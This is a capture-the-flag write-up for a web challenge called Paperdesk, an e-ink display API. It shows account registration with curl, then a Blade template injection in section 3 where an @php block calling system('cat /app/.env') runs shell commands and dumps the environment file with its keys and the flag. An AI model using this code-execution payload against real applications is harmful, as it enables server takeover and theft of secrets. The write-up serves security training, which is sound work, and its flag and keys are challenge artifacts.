# Paperdesk Writeup

*web: medium*

## 1. Initial Recon

paperdesk display console — an e-ink display API. the markup is compiled by the templating engine (laravel blade, same as upstream) and the resulting view is returned. accounts are self service and every account gets its own device.

the challenge says the platform secret is where production keeps it — in the application's environment file. read it.

![paperdesk console](screenshots/01-console.png)

## 2. Getting a Token and a Device

the console page says every `/api` call needs a bearer token, register once with `POST /api/register`.

```
$ curl -i -s -X POST http://localhost:8084/api/register -H 'Content-Type: application/json' -d '{"email":"user@gmail.com","password":"123456"}'
HTTP/1.1 201 Created
{"api_token":"3ced0720e374cd66eb0e74a33478b29c"}
```

pasted the token into the console, clicked Create device (office-desk) -> Device #1 ready.

## 3. Blade Injection

the markup box default is already showing what the app does:

```php
@php
    echo "hello from the display";
@endphp
```

so user markup is compiled by `BladeCompiler` and eval'd. `@php` runs raw php, there's no sandbox.

the app lives in `/app` (the webroot is `/var/www/html`, so `../../../app/.env` would also work from there). payload:

```php
@php
    system('cat /app/.env');
@endphp
```

pressed Render & push and the rendered output was:

![rendered env with flag](screenshots/02-rendered-env.png)

```
APP_NAME=paperdesk
APP_ENV=production
APP_KEY=base64:Zm9ybXMtaXMtbm90LWEtc2VjcmV0LXN0b3JlLXJlYWxseQ==
DB_DSN=sqlite:/var/lib/paperdesk/paperdesk.sqlite
# the platform secret the render sandbox is supposed to keep out of reach
PLATFORM_SECRET=rectf26{bl4d3_c0mp1l3s_wh4t_y0u_g1v3_1t}
```

the "render sandbox" is just blade compiling and evaluating whatever we give it.

```
rectf26{bl4d3_c0mp1l3s_wh4t_y0u_g1v3_1t}
```
